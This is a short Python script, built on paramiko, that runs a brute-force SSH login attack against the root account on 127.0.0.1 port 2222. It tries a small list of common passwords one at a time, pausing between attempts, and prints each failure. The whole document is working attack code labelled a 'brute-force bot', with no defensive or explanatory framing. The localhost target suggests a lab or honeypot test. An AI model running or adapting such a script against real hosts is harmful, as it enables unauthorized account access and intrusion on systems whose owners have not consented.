
import paramiko
import time

target = "127.0.0.1"
port = 2222
user = "root"
passwords = ["123456", "password", "admin123", "letmein", "wrongpass"]

print(f"[*] LAUNCHING BRUTE-FORCE BOT ON {target}:{port}...")

ssh = paramiko.SSHClient()
ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())

for pwd in passwords:
    try:
        print(f"[*] Bot attempting password: {pwd}")
        ssh.connect(target, port=port, username=user, password=pwd)
    except paramiko.AuthenticationException:
        print(f"[-] Auth Failed: {pwd}")
    except Exception as e:
        print(f"[!] Connection Error: {e}")
       
    time.sleep(1)
